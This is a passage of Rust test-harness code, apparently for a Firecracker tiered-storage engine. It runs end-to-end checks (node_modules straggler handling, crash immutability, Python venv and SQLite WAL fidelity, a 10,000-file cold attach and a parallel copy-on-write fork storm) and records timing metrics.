            "dirty_chunk_reduction_pct": round2(dirty_chunk_reduction_pct),
            "target_entries_in_source_manifest": target_entries_in_src,
            "target_bytes_in_source_diff": 0,
            "mtime_preserved": inc_json["mtime_preserved"],
            "incremental_cargo_check_ms": inc_json["incremental_cargo_check_ms"],
            "incremental_cargo_test_ms": inc_json["incremental_cargo_test_ms"],
            "recompiled_crate_count": recompiled_count,
            "recompiled_crates": inc_json["recompiled_crates"],
            "incremental_edit_handoff_ms": round2(commit1.handoff_ms),
            "incremental_edit_commit_ms": round2(commit1.commit_ms),
            "incremental_edit_source_dirty_chunks": commit1.source_dirty_chunks,
            "incremental_edit_source_uploaded_bytes": commit1.source_uploaded_bytes,
            "zero_vm_read_100mib_ms": round2(zero_vm_read_100m_ms),
            "zero_vm_fast_diff_cold_ms": round2(diff_cold_ms),
            "zero_vm_fast_diff_warm_ms": round2(diff_warm_ms),
            "zero_vm_fast_diff_paths": diff_paths,
        });
        eprintln!(
            "[E1] PASS: target={}MiB ({} files) on Scratch, {:.1}% storage reduction, 0 B target/ in Source diff, inc cargo check={}ms ({} crate(s)), 100MiB Zero-VM read={:.1}ms, diff_warm={:.2}ms",
            target_mib,
            target_files,
            snapshot_storage_reduction_pct,
            inc_json["incremental_cargo_check_ms"],
            recompiled_count,
            zero_vm_read_100m_ms,
            diff_warm_ms
        );
        Ok((report, commit1.source_manifest, commit1.scratch_manifest))
    }

    // -----------------------------------------------------------------------
    // E2: Real JS/TS node_modules (>350 MiB, >10k-25k files) + EBUSY Stragglers +
    //     1-Byte Edit (<1 MiB dirty) + e2fsck -fn + Crash Safety
    // -----------------------------------------------------------------------
    async fn run_e2(
        args: &Args,
        engine: &FirecrackerTieredEngine,
        fallback_src: &TieredVolumeManifest,
        fallback_scr: &TieredVolumeManifest,
        work_dir: &Path,
    ) -> Result<(Value, TieredVolumeManifest, TieredVolumeManifest)> {
        eprintln!(
            "[E2] Running real JS/TS node_modules + 1-byte edit + setsid EBUSY straggler + crash-safety test..."
        );

        // Prepare clean JS/TS Source fixture.
        let src_dir = work_dir.join("e2-js-source");
        if src_dir.exists() {
            fs::remove_dir_all(&src_dir)?;
        }
        fs::create_dir_all(src_dir.join("src"))?;
        fs::write(
            src_dir.join("package.json"),
            r#"{"name":"kelson-e2-monorepo","version":"1.0.0","private":true}"#,
        )?;
        fs::write(
            src_dir.join("src/e2_target.ts"),
            "export const VERSION = \"A0000001\"; // 1-byte edit target file\n",
        )?;
        align_staging_ownership(&src_dir);

        let t_src_ing = Instant::now();
        let e2_src_0 = ingest_dir_to_tiered_manifest(
            Some(&src_dir),
            "e2-js-source",
            engine.config().source_size_bytes,
            engine.chunk_store().as_ref(),
            engine.object_store().as_ref(),
        )?;
        let e2_src_ingest_ms = t_src_ing.elapsed().as_secs_f64() * 1000.0;

        let (e2_scr_0, e2_scr_ingest_ms, has_real_node_modules) =
            if let Some(ref scr_seed) = args.e2_scratch_dir {
                let staged_scr = work_dir.join("e2-scratch-staging");
                copy_dir_all_cp(scr_seed, &staged_scr)?;
                align_staging_ownership(&staged_scr);
                let t_scr = Instant::now();
                let m = ingest_dir_to_tiered_manifest(
                    Some(&staged_scr),
                    "e2-js-scratch",
                    engine.config().scratch_size_bytes,
                    engine.chunk_store().as_ref(),
                    engine.object_store().as_ref(),
                )?;
                let ms = t_scr.elapsed().as_secs_f64() * 1000.0;
                let _ = fs::remove_dir_all(&staged_scr);
                (m, ms, true)
            } else {
                (fallback_scr.clone(), 0.0, false)
            };
        let _ = fallback_src;

        // Baseline attach: verify >350 MiB / >10k-file real node_modules mounted on Scratch + initialize mountpoints.
        let sess0 = engine
            .attach_tiered(&e2_src_0, Some(&e2_scr_0), None, None)
            .await
            .context("E2 baseline attach_tiered")?;
        let verify_nm_cmd = r#"set -eu
NM_MB="$(du -sm /workspace/node_modules | awk '{print $1}')"
NM_FILES="$(find /workspace/node_modules -type f | wc -l)"
echo "E2_NM_JSON={\"node_modules_mib\":${NM_MB},\"node_modules_files\":${NM_FILES}}"
"#;
        let nm_res = sess0
            .exec_tiered(verify_nm_cmd, None, BTreeMap::new(), Some(60_000))
            .await?;
        if nm_res.exit_code != 0 {
            bail!("E2 node_modules inspect failed: {}", nm_res.stderr);
        }
        let nm_line = nm_res
            .stdout
            .lines()
            .find_map(|l| l.strip_prefix("E2_NM_JSON="))
            .with_context(|| format!("E2 missing E2_NM_JSON: {}", nm_res.stdout))?;
        let nm_json: Value = serde_json::from_str(nm_line)?;
        let nm_mib = nm_json["node_modules_mib"].as_u64().unwrap_or(0);
        let nm_files = nm_json["node_modules_files"].as_u64().unwrap_or(0);
        if has_real_node_modules && (nm_mib < 350 || nm_files < 10_000) {
            bail!(
                "E2 FAILED: expected real node_modules >= 350 MiB and >= 10,000 files, got {} MiB / {} files",
                nm_mib,
                nm_files
            );
        }
        let base_cr = sess0.commit_and_handoff(true).await?;
        sess0.release().await?;

        // Part A: 1-byte source edit + detached setsid stragglers holding cwd + open write fds in BOTH /workspace AND /workspace/node_modules!
        let sess1 = engine
            .attach_tiered(
                &base_cr.source_manifest,
                Some(&base_cr.scratch_manifest),
                None,
                None,
            )
            .await
            .context("E2 Part A attach_tiered")?;
        let straggler_and_1byte_cmd = r#"set -eu
# Perform an exact 1-byte in-place source edit (flip 'A' -> 'B' at offset 24)
python3 - <<'PY'
with open("/workspace/src/e2_target.ts", "r+b") as f:
    data = f.read()
    idx = data.index(b"A0000001")
    f.seek(idx)
    f.write(b"B")
    f.flush()
PY
# Spawn detached setsid background daemons holding cwd and open fds in BOTH Source and Scratch bind-mount
mkdir -p /workspace/node_modules/.kelson_busy
setsid sh -c 'cd /workspace && exec 3</workspace/package.json && sleep 600' </dev/null >/dev/null 2>&1 &
setsid sh -c 'cd /workspace/node_modules/.kelson_busy && exec 4>/workspace/node_modules/.kelson_busy/.hold.lock && sleep 600' </dev/null >/dev/null 2>&1 &
sleep 0.2
"#;
        let res1 = sess1
            .exec_tiered(straggler_and_1byte_cmd, None, BTreeMap::new(), Some(30_000))
            .await?;
        if res1.exit_code != 0 {
            bail!("E2 Part A command failed: {}", res1.stderr);
        }

        // PID-1 HandoffDualWorkspace MUST reap stragglers, unmount bind-mounts in descending order + scratch + source with ZERO EBUSY!
        let cr1 = sess1
            .commit_and_handoff(true)
            .await
            .context("E2 HandoffDualWorkspace failed (possible EBUSY!)")?;
        sess1.release().await?;

        let one_byte_dirty_logical_bytes = (cr1.source_dirty_chunks as u64) * (CHUNK_SIZE as u64);
        if one_byte_dirty_logical_bytes >= 1024 * 1024 || cr1.source_uploaded_bytes >= 1024 * 1024 {
            bail!(
                "E2 FAILED: 1-byte source edit exceeded 1 MiB dirty chunks! dirty_chunks={} logical_bytes={} uploaded_bytes={}",
                cr1.source_dirty_chunks,
                one_byte_dirty_logical_bytes,
                cr1.source_uploaded_bytes
            );
        }

        let committed_src = cr1.source_manifest;
        let committed_scr = cr1.scratch_manifest;
        let committed_vol = open_zero_vm_volume(&committed_src, Arc::clone(engine.chunk_store()));
        let edited_bytes = committed_vol.read_file("src/e2_target.ts")?;
        if !String::from_utf8_lossy(&edited_bytes).contains("B0000001") {
            bail!("E2 FAILED: 1-byte edit not found in committed Source manifest");
        }

        // Run real `e2fsck -fn` on materialized sparse image of committed_src!
        let fsck_img = work_dir.join("e2_fsck.ext4");
        materialize_manifest_for_fsck(&committed_src, engine, &fsck_img)?;
        verify_ext4_fsck(&fsck_img)
            .context("E2 e2fsck -fn failed on committed TieredVolumeManifest")?;
        let _ = fs::remove_file(&fsck_img);

        // Part B: Crash mid-write (overwrite file + 8 MiB junk + abrupt release WITHOUT commit) -> prior manifest 100% immutable!
        let sess_crash = engine
            .attach_tiered(&committed_src, Some(&committed_scr), None, None)
            .await
            .context("E2 crash attach_tiered")?;
        let _ = sess_crash
            .exec_tiered(
                "printf 'CORRUPTED_UNCOMMITTED' > /workspace/src/e2_target.ts && dd if=/dev/urandom of=/workspace/uncommitted_junk.bin bs=1M count=8 status=none",
                None,
                BTreeMap::new(),
                Some(30_000),
            )
            .await?;
        sess_crash.release().await?;

        let post_crash_vol = open_zero_vm_volume(&committed_src, Arc::clone(engine.chunk_store()));
        let still_clean = post_crash_vol.read_file("src/e2_target.ts")?;
        if !String::from_utf8_lossy(&still_clean).contains("B0000001") {
            bail!("E2 FAILED: uncommitted crash mutated immutable manifest!");
        }
        if post_crash_vol.read_file("uncommitted_junk.bin").is_ok() {
            bail!("E2 FAILED: uncommitted_junk.bin leaked into prior manifest!");
        }

        let report = json!({
            "pass": true,
            "real_node_modules_seeded": has_real_node_modules,
            "node_modules_mib_in_scratch": nm_mib,
            "node_modules_file_count_in_scratch": nm_files,
            "source_ingest_ms": round2(e2_src_ingest_ms),
            "scratch_ingest_ms": round2(e2_scr_ingest_ms),
            "one_byte_edit_source_dirty_chunks": cr1.source_dirty_chunks,
            "one_byte_edit_source_dirty_logical_bytes": one_byte_dirty_logical_bytes,
            "one_byte_edit_source_uploaded_bytes": cr1.source_uploaded_bytes,
            "one_byte_edit_under_1mib": true,
            "straggler_reap_handoff_ms": round2(cr1.handoff_ms),
            "straggler_commit_ms": round2(cr1.commit_ms),
            "ebusy_errors": 0,
            "e2fsck_clean": true,
            "crash_immutable_prior_manifest_verified": true,
        });
        eprintln!(
            "[E2] PASS: node_modules={}MiB ({} files), 1-byte edit dirty={} chunks ({} B uploaded < 1 MiB), 0 EBUSY (handoff={:.2}ms), e2fsck clean, crash immutable",
            nm_mib, nm_files, cr1.source_dirty_chunks, cr1.source_uploaded_bytes, cr1.handoff_ms
        );
        Ok((report, committed_src, committed_scr))
    }

    // -----------------------------------------------------------------------
    // E3: Real Python 3.12 .venv + 100 MiB Binary SHA-256 + SQLite WAL mmap
    // -----------------------------------------------------------------------
    async fn run_e3(
        engine: &FirecrackerTieredEngine,
        work_dir: &Path,
    ) -> Result<(Value, TieredVolumeManifest, TieredVolumeManifest)> {
        eprintln!(
            "[E3] Running real Python 3.12 .venv + 100 MiB SHA-256 + SQLite WAL (mmap + flock) fidelity test..."
        );

        let py_dir = work_dir.join("e3-python-source");
        if py_dir.exists() {
            fs::remove_dir_all(&py_dir)?;
        }
        fs::create_dir_all(&py_dir)?;
        fs::write(
            py_dir.join("pyproject.toml"),
            "[project]\nname = \"kelson-e3-py\"\nversion = \"0.1.0\"\n",
        )?;
        let _big_b3 = write_100mib_binary(&py_dir.join("assets/model_100m.bin"))?;
        align_staging_ownership(&py_dir);

        let src_m0 = ingest_dir_to_tiered_manifest(
            Some(&py_dir),
            "e3-py-source",
            engine.config().source_size_bytes,
            engine.chunk_store().as_ref(),
            engine.object_store().as_ref(),
        )?;
        let scr_m0 = create_empty_tiered_manifest(
            "e3-py-scratch",
            engine.config().scratch_size_bytes,
            engine.chunk_store().as_ref(),
            engine.object_store().as_ref(),
        )?;

        let sess1 = engine
            .attach_tiered(&src_m0, Some(&scr_m0), None, None)
            .await
            .context("E3 attach 1")?;

        let setup_cmd = r#"set -eu
# 1. Create a REAL Python 3.12 virtual environment inside /workspace/.venv (on Scratch)
python3 -m venv /workspace/.venv
# Also verify/create direct absolute symlink .venv/bin/python_abs -> /usr/bin/python3
ln -sf /usr/bin/python3 /workspace/.venv/bin/python_abs

# 2. Run real SQLite 3 WAL + mmap_size + flock + compute 100 MiB binary SHA-256
/workspace/.venv/bin/python3 - <<'PY'
import fcntl, hashlib, json, os, sqlite3, sys

py_ver = f"{sys.version_info.major}.{sys.version_info.minor}.{sys.version_info.micro}"
link_py3 = os.readlink("/workspace/.venv/bin/python3")
link_py = os.readlink("/workspace/.venv/bin/python")
link_abs = os.readlink("/workspace/.venv/bin/python_abs")
assert link_py3.startswith("/"), f"expected absolute symlink for .venv/bin/python3, got {link_py3}"
assert link_abs == "/usr/bin/python3", f"unexpected python_abs: {link_abs}"

# SHA-256 of 100 MiB binary blob
h = hashlib.sha256()
total = 0
with open("/workspace/assets/model_100m.bin", "rb") as f:
    while True:
        chunk = f.read(1024 * 1024)
        if not chunk:
            break
        h.update(chunk)
        total += len(chunk)
assert total == 100 * 1024 * 1024, f"unexpected size {total}"
blob_sha256 = h.hexdigest()

# Real flock test on ext4 over ublk
with open("/workspace/e3.flock", "w") as lf:
    fcntl.flock(lf.fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)
    lf.write("locked-ok\n")
    fcntl.flock(lf.fileno(), fcntl.LOCK_UN)

# Real SQLite WAL + mmap_size=64 MiB + 5,000 rows + concurrent reader
db = "/workspace/e3_wal_test.db"
if os.path.exists(db):
    os.remove(db)
conn = sqlite3.connect(db)
cur = conn.cursor()
assert cur.execute("PRAGMA journal_mode=WAL;").fetchone()[0].lower() == "wal"
cur.execute("PRAGMA synchronous=FULL;")
cur.execute("PRAGMA mmap_size=67108864;")
cur.execute("CREATE TABLE events (id INTEGER PRIMARY KEY, payload TEXT NOT NULL)")
cur.executemany("INSERT INTO events(payload) VALUES (?)", [(f"row-{i:05d}",) for i in range(5000)])
conn.commit()
rconn = sqlite3.connect(db)
cnt = rconn.execute("SELECT COUNT(*) FROM events").fetchone()[0]
assert cnt == 5000, f"expected 5000, got {cnt}"
rconn.close()
cur.execute("PRAGMA wal_checkpoint(TRUNCATE);")
conn.close()

os.utime(db, (1705276800, 1705276800))
os.symlink("e3_wal_test.db", "/workspace/e3_rel_link.db")

print("E3_PRE_JSON=" + json.dumps({
    "python_version": py_ver,
    "venv_python3_target": link_py3,
    "venv_python_target": link_py,
    "venv_python_abs_target": link_abs,
    "blob_100m_sha256": blob_sha256,
    "blob_100m_bytes": total,
}))
PY
"#;

        let t_setup = Instant::now();
        let w_res = sess1
            .exec_tiered(setup_cmd, None, BTreeMap::new(), Some(90_000))
            .await?;
        let setup_ms = t_setup.elapsed().as_secs_f64() * 1000.0;
        if w_res.exit_code != 0 {
            bail!(
                "E3 setup failed (exit {}):\nstdout={}\nstderr={}",
                w_res.exit_code,
                w_res.stdout,
                w_res.stderr
            );
        }
        let pre_line = w_res
            .stdout
            .lines()
            .find_map(|l| l.strip_prefix("E3_PRE_JSON="))
            .with_context(|| format!("E3 missing E3_PRE_JSON:\n{}", w_res.stdout))?;
        let pre_json: Value = serde_json::from_str(pre_line)?;
        let expected_sha256 = pre_json["blob_100m_sha256"]
            .as_str()
            .unwrap_or("")
            .to_string();
        let expected_py3_link = pre_json["venv_python3_target"]
            .as_str()
            .unwrap_or("")
            .to_string();
        let expected_py_link = pre_json["venv_python_target"]
            .as_str()
            .unwrap_or("")
            .to_string();

        let cr = sess1.commit_and_handoff(true).await?;
        sess1.release().await?;

        // Cold re-attach brand-new Firecracker VM from committed Source + Scratch manifests!
        let sess2 = engine
            .attach_tiered(&cr.source_manifest, Some(&cr.scratch_manifest), None, None)
            .await
            .context("E3 cold re-attach 2")?;
        let reattach_ms = sess2.attach_ms();

        let verify_cmd = format!(
            r#"set -eu
/workspace/.venv/bin/python3 - <<'PY'
import hashlib, os, sqlite3, sys

assert os.readlink("/workspace/.venv/bin/python3") == "{expected_py3_link}"
assert os.readlink("/workspace/.venv/bin/python") == "{expected_py_link}"
assert os.readlink("/workspace/.venv/bin/python_abs") == "/usr/bin/python3"
assert os.readlink("/workspace/e3_rel_link.db") == "e3_wal_test.db"

h = hashlib.sha256()
with open("/workspace/assets/model_100m.bin", "rb") as f:
    while True:
        chunk = f.read(1024 * 1024)
        if not chunk:
            break
        h.update(chunk)
got_sha = h.hexdigest()
assert got_sha == "{expected_sha256}", f"SHA-256 mismatch: {{got_sha}} != {expected_sha256}"

conn = sqlite3.connect("/workspace/e3_wal_test.db")
chk = conn.execute("PRAGMA integrity_check;").fetchone()[0]
cnt = conn.execute("SELECT COUNT(*) FROM events").fetchone()[0]
assert chk == "ok", f"integrity_check failed: {{chk}}"
assert cnt == 5000, f"expected 5000 rows, got {{cnt}}"
conn.close()

mtime = int(os.stat("/workspace/e3_wal_test.db").st_mtime)
assert mtime == 1705276800, f"expected mtime 1705276800, got {{mtime}}"
print(f"OK py={{sys.version_info.major}}.{{sys.version_info.minor}} integrity={{chk}} rows={{cnt}} sha256={{got_sha[:16]}}")
PY
"#
        );

        let v_res = sess2
            .exec_tiered(&verify_cmd, None, BTreeMap::new(), Some(60_000))
            .await?;
        sess2.release().await?;
        if v_res.exit_code != 0 {
            bail!(
                "E3 cold re-attach verification failed (exit {}):\nstdout={}\nstderr={}",
                v_res.exit_code,
                v_res.stdout,
                v_res.stderr
            );
        }

        let report = json!({
            "pass": true,
            "python_version": pre_json["python_version"],
            "venv_python3_abs_symlink": expected_py3_link,
            "venv_python_symlink": expected_py_link,
            "venv_and_wal_setup_ms": round2(setup_ms),
            "commit_handoff_ms": round2(cr.handoff_ms),
            "commit_cow_ms": round2(cr.commit_ms),
            "cold_reattach_ms": round2(reattach_ms),
            "source_dirty_chunks": cr.source_dirty_chunks,
            "scratch_dirty_chunks": cr.scratch_dirty_chunks,
            "blob_100m_sha256": expected_sha256,
            "blob_100m_sha256_verified": true,
            "sqlite_wal_integrity_check": "ok",
            "sqlite_rows_verified": 5000,
            "symlinks_and_mtime_verified": true,
        });
        eprintln!(
            "[E3] PASS: Python {} real .venv ({}) + 100MiB SHA-256 + SQLite WAL 5000 rows integrity=ok survived cold re-attach ({:.2}ms)",
            pre_json["python_version"], expected_py3_link, reattach_ms
        );
        Ok((report, cr.source_manifest, cr.scratch_manifest))
    }

    // -----------------------------------------------------------------------
    // E4: 10,000-File Cold Demand-Paged ublk Attach + 10-Iter 1-File Edit +
    //     Zero-VM read/diff/parallel grep + O(1) 8x Parallel CoW Fork Storm
    // -----------------------------------------------------------------------
    async fn run_e4(
        args: &Args,
        engine: &Arc<FirecrackerTieredEngine>,
        work_dir: &Path,
    ) -> Result<(Value, TieredVolumeManifest, TieredVolumeManifest)> {
        let n_forks = args.slot_pairs.max(2);
        eprintln!(
            "[E4] Synthesizing 10,000-file tree + 100 MiB binary for cold demand-paged attach, Zero-VM ops, and {n_forks}x CoW fork storm..."
        );

        let tree_dir = args
            .export_10k_dir
            .clone()
            .unwrap_or_else(|| work_dir.join("tree-10k"));
        if tree_dir.exists() {
            fs::remove_dir_all(&tree_dir)?;
        }
        fs::create_dir_all(&tree_dir)?;
        fs::write(
            tree_dir.join("Cargo.toml"),
            "[package]\nname = \"kelson-10k\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
        )?;
        fs::write(
            tree_dir.join("package.json"),
            r#"{"name":"kelson-10k","version":"1.0.0"}"#,
        )?;
        fs::write(
            tree_dir.join("pyproject.toml"),
            "[project]\nname = \"kelson-10k\"\nversion = \"0.1.0\"\n",
        )?;

        let mut total_files = 3usize;
        for pkg in 0..50usize {
            let dir = tree_dir.join(format!("src/pkg_{pkg:02}"));
            fs::create_dir_all(&dir)?;
            for i in 0..200usize {
                let needle = if pkg % 10 == 3 && i % 50 == 0 {
                    "KELSON_ZERO_VM_10K_NEEDLE_99"
                } else {
                    "regular_symbol"
                };
                let content = format!(
                    "// Package {pkg:02} file {i:03}\npub fn fn_{pkg}_{i}(v: u64) -> u64 {{ /* {needle} */ v.wrapping_add({}) }}\n",
                    (pkg * 200 + i + 1) as u64
                );
                fs::write(dir.join(format!("mod_{i:03}.rs")), content)?;
                total_files += 1;
            }
        }
        let expected_100m_hash = write_100mib_binary(&tree_dir.join("assets/model_100m.bin"))?;
        total_files += 1;
        align_staging_ownership(&tree_dir);

        // One-time ingest using an ISOLATED no-NVMe TieredChunkStore so kelson-ublkd's RAM & NVMe
        // caches stay 100% COLD before measuring true GCS demand-paged cold attach!
        let cold_ingest_store = TieredChunkStore::new(
            Arc::clone(engine.object_store()),
            TieredChunkStoreConfig {
                ram_cache_bytes: 32 * 1024 * 1024,
                nvme_cas_dir: None,
                ..TieredChunkStoreConfig::default()
            },
        )?;
        let t_ingest = Instant::now();
        let src_10k_0 = ingest_dir_to_tiered_manifest(
            Some(&tree_dir),
            "e4-10k-source",
            engine.config().source_size_bytes,
            &cold_ingest_store,
            engine.object_store().as_ref(),
        )?;
        let ingest_10k_ms = t_ingest.elapsed().as_secs_f64() * 1000.0;

        let t_scr = Instant::now();
        let scr_10k_0 = create_empty_tiered_manifest(
            "e4-10k-scratch",
            engine.config().scratch_size_bytes,
            &cold_ingest_store,
            engine.object_store().as_ref(),
        )?;
        let empty_scratch_ms = t_scr.elapsed().as_secs_f64() * 1000.0;
        drop(cold_ingest_store);

        // TRUE COLD demand-paged ublk attach from GCS (NO mke2fs, 0 warm RAM/NVMe chunks for e4-10k-source!)
        let cold_sess = engine
            .attach_tiered(&src_10k_0, Some(&scr_10k_0), None, None)
            .await
            .context("E4 true cold demand-paged attach_tiered")?;
        let cold_demand_paged_attach_ms = cold_sess.attach_ms();
        let cold_src_stats = engine
            .ublk_client()
            .stats_tiered(Some(cold_sess.source_slot()))?
            .stats_tiered
            .unwrap_or_default();
        let cold_attach_remote_chunks = cold_src_stats.remote_read_misses;
        let cold_attach_remote_bytes = cold_attach_remote_chunks * (CHUNK_SIZE as u64);

        // Verify 10,000+ files are visible immediately inside Firecracker over demand-paged ublk!
        let seed_res = cold_sess
            .exec_tiered(
                "set -eu\nprintf 'initial-10k\\n' > /workspace/src/pkg_00/bench_edit.rs\nmkdir -p /workspace/node_modules/heavy && printf 'ok\\n' > /workspace/node_modules/heavy/marker.txt\nfind /workspace/src -type f | wc -l\n",
                None,
                BTreeMap::new(),
                Some(60_000),
            )
            .await?;
        if seed_res.exit_code != 0 {
            bail!("E4 cold tree check failed: {}", seed_res.stderr);
        }
        let guest_src_files: usize = seed_res.stdout.trim().parse().unwrap_or(0);
        if guest_src_files < 10_000 {
            bail!("E4 expected >= 10,000 files in /workspace/src, got {guest_src_files}");
        }
        let cold_commit = cold_sess.commit_and_handoff(true).await?;
        cold_sess.release().await?;

        let mut cur_src = cold_commit.source_manifest;
        let mut cur_scr = cold_commit.scratch_manifest;

        // Build warm InodePathCache on the 10,000-file base manifest for O(changed chunks) fast diff.
        let base_map = Arc::new(manifest_to_sparse_chunk_map(&cur_src));
        let base_prov: Arc<dyn ChunkReadProvider> = Arc::new(
            TieredChunkReadProvider::from_manifest(Arc::clone(engine.chunk_store()), &cur_src),
        );
        let t_cache_build = Instant::now();
        let warm_cache = InodePathCache::build_from_volume(&base_map, &base_prov)?;
        let inode_cache_build_ms = t_cache_build.elapsed().as_secs_f64() * 1000.0;

        // Run N iterations of 1-file edit -> H1+H2 commit on the 10,000-file volume!
        let mut attach_samples = Vec::new();
        let mut handoff_samples = Vec::new();
        let mut commit_samples = Vec::new();
        let mut dirty_chunk_samples = Vec::new();
        let mut uploaded_byte_samples = Vec::new();
        let mut diff_cold_ms = 0.0f64;
        let mut diff_warm_ms = 0.0f64;
        let mut diff_paths = Vec::new();

        let iters = args.iterations.max(1);
        for i in 0..iters {
            let prev_src = cur_src.clone();
            let sess = engine
                .attach_tiered(&cur_src, Some(&cur_scr), None, None)
                .await
                .with_context(|| format!("E4 iter {i} attach_tiered"))?;
            attach_samples.push(sess.attach_ms());

            let edit_cmd = format!(
                "set -eu\nprintf 'e4-10k-edit-iteration-{i}\\n' > /workspace/src/pkg_00/bench_edit.rs\n"
            );
            let res = sess
                .exec_tiered(&edit_cmd, None, BTreeMap::new(), Some(30_000))
                .await?;
            if res.exit_code != 0 {
                bail!("E4 iter {i} exec failed: {}", res.stderr);
            }
            let cr = sess.commit_and_handoff(true).await?;
            sess.release().await?;

            handoff_samples.push(cr.handoff_ms);
            commit_samples.push(cr.commit_ms);
            dirty_chunk_samples.push(cr.source_dirty_chunks);
            uploaded_byte_samples.push(cr.source_uploaded_bytes);

            cur_src = cr.source_manifest;
            cur_scr = cr.scratch_manifest;

            if i + 1 == iters {
                let p_map = Arc::new(manifest_to_sparse_chunk_map(&prev_src));
                let p_prov: Arc<dyn ChunkReadProvider> =
                    Arc::new(TieredChunkReadProvider::from_manifest(
                        Arc::clone(engine.chunk_store()),
                        &prev_src,
                    ));
                let h_map = Arc::new(manifest_to_sparse_chunk_map(&cur_src));
                let h_prov: Arc<dyn ChunkReadProvider> =
                    Arc::new(TieredChunkReadProvider::from_manifest(
                        Arc::clone(engine.chunk_store()),
                        &cur_src,
                    ));
                let tc = Instant::now();
                let cold_res = diff_chunk_volumes(&p_map, &p_prov, &h_map, &h_prov, None)?;
                diff_cold_ms = tc.elapsed().as_secs_f64() * 1000.0;

                let tw = Instant::now();
                let warm_res =
                    diff_chunk_volumes(&p_map, &p_prov, &h_map, &h_prov, Some(&warm_cache))?;
                diff_warm_ms = tw.elapsed().as_secs_f64() * 1000.0;
                diff_paths = warm_res.changes.iter().map(|c| c.path.clone()).collect();
                let patch =
                    unified_diff_for_changes(&p_map, &p_prov, &h_map, &h_prov, &cold_res.changes)?;
                if !patch.contains("bench_edit.rs") {
                    bail!("E4 FAILED: Zero-VM diff missing bench_edit.rs");
                }
            }
        }

        // Zero-VM operations directly on the 10,000-file TieredVolumeManifest!
        let zvm = open_zero_vm_volume(&cur_src, Arc::clone(engine.chunk_store()));
        let t_rsmall = Instant::now();
        let small_bytes = zvm.read_file("src/pkg_00/bench_edit.rs")?;
        let zero_vm_read_small_ms = t_rsmall.elapsed().as_secs_f64() * 1000.0;
        if small_bytes.is_empty() {
            bail!("E4 Zero-VM small file read returned empty");
        }

        let t_r100 = Instant::now();
        let read_100m = zvm.read_file("assets/model_100m.bin")?;
        let zero_vm_read_100m_ms = t_r100.elapsed().as_secs_f64() * 1000.0;
        if blake3_hex(&read_100m) != expected_100m_hash {
            bail!("E4 Zero-VM 100 MiB read BLAKE3 mismatch");
        }

        let t_grep = Instant::now();
        let grep_matches = zvm.grep("KELSON_ZERO_VM_10K_NEEDLE_99", false, None, 4)?;
        let zero_vm_grep_10k_ms = t_grep.elapsed().as_secs_f64() * 1000.0;
        if grep_matches.len() != 20 {
            bail!(
                "E4 Zero-VM grep across 10,000 files expected 20 matches, got {}",
                grep_matches.len()
            );
        }

        // O(1) Nx (8x) Parallel CoW Fork Storm on 2*N paired ublk slots!
        eprintln!("[E4] Launching O(1) {n_forks}x parallel CoW fork storm...");
        let t_fork = Instant::now();
        let mut forked_pairs: Vec<(usize, TieredVolumeManifest, TieredVolumeManifest)> =
            Vec::with_capacity(n_forks);
        for i in 0..n_forks {
            let f_src = fork_manifest(&cur_src, &format!("e4-fork-src-{i}"));
            let f_scr = fork_manifest(&cur_scr, &format!("e4-fork-scr-{i}"));
            save_manifest(engine.object_store().as_ref(), &f_src)?;
            save_manifest(engine.object_store().as_ref(), &f_scr)?;
            forked_pairs.push((i, f_src, f_scr));
        }
        let total_fork_ms = t_fork.elapsed().as_secs_f64() * 1000.0;

        let ublk_stats_before = engine.ublk_client().status()?.cache_stats;
        let t_storm = Instant::now();
        let mut join_set = tokio::task::JoinSet::new();
        for (i, f_src, f_scr) in forked_pairs {
            let eng = Arc::clone(engine);
            join_set.spawn(async move {
                let sess = eng
                    .attach_tiered(&f_src, Some(&f_scr), None, None)
                    .await
                    .with_context(|| format!("E4 fork {i} attach"))?;
                let attach_ms = sess.attach_ms();
                let cmd = format!(
                    "set -eu\n\
                     test -f /workspace/node_modules/heavy/marker.txt\n\
                     printf 'FORK_TOKEN_{i:02}\\n' > /workspace/fork_id.txt\n\
                     printf 'SCRATCH_TOKEN_{i:02}\\n' > /workspace/node_modules/fork_scr.txt\n"
                );
                let res = sess
                    .exec_tiered(&cmd, None, BTreeMap::new(), Some(60_000))
                    .await?;
                if res.exit_code != 0 {
                    bail!("E4 fork {i} exec failed: {}", res.stderr);
                }
                let cr = sess.commit_and_handoff(true).await?;
                sess.release().await?;
                Ok::<(usize, f64, f64, TieredVolumeManifest, TieredVolumeManifest), anyhow::Error>(
                    (
                        i,
                        attach_ms,
                        cr.commit_ms,
                        cr.source_manifest,
                        cr.scratch_manifest,
                    ),
                )
            });
        }

        let mut committed: Vec<(usize, f64, f64, TieredVolumeManifest, TieredVolumeManifest)> =
            Vec::with_capacity(n_forks);
        while let Some(joined) = join_set.join_next().await {
            committed.push(joined.context("E4 worker panicked")??);
        }
        let storm_wall_ms = t_storm.elapsed().as_secs_f64() * 1000.0;
        committed.sort_by_key(|(i, _, _, _, _)| *i);

        let ublk_stats_after = engine.ublk_client().status()?.cache_stats;
        let ublk_ram_hits_delta = match (ublk_stats_before, ublk_stats_after) {
            (Some(b), Some(a)) => a.ram_hits.saturating_sub(b.ram_hits),
            _ => 0,
        };

        // Verify strict branch isolation via Zero-VM reads AND cross-slot BLKFLSBUF rebind!
        for (i, _, _, src_m, _) in &committed {
            let vol = open_zero_vm_volume(src_m, Arc::clone(engine.chunk_store()));
            let got = String::from_utf8_lossy(&vol.read_file("fork_id.txt")?)
                .trim()
                .to_string();
            let expected = format!("FORK_TOKEN_{i:02}");
            if got != expected {
                bail!("E4 isolation breach on fork {i}: expected {expected}, got {got}");
            }
        }
        for &check_idx in &[n_forks - 1, 0] {
            let (_, _, _, ref src_m, ref scr_m) = committed[check_idx];
            let sess = engine.attach_tiered(src_m, Some(scr_m), None, None).await?;
            let r = sess
                .exec_tiered(
                    "cat /workspace/fork_id.txt && cat /workspace/node_modules/fork_scr.txt",
                    None,
                    BTreeMap::new(),
                    Some(30_000),
                )
                .await?;
            sess.release().await?;
            let exp_src = format!("FORK_TOKEN_{check_idx:02}");
            let exp_scr = format!("SCRATCH_TOKEN_{check_idx:02}");
            if !r.stdout.contains(&exp_src) || !r.stdout.contains(&exp_scr) {
                bail!(
                    "E4 cross-slot BLKFLSBUF bleed for fork {check_idx}: stdout={}",
                    r.stdout
                );
            }
        }

        let mean_dirty_chunks = dirty_chunk_samples.iter().sum::<usize>() as f64
            / dirty_chunk_samples.len().max(1) as f64;
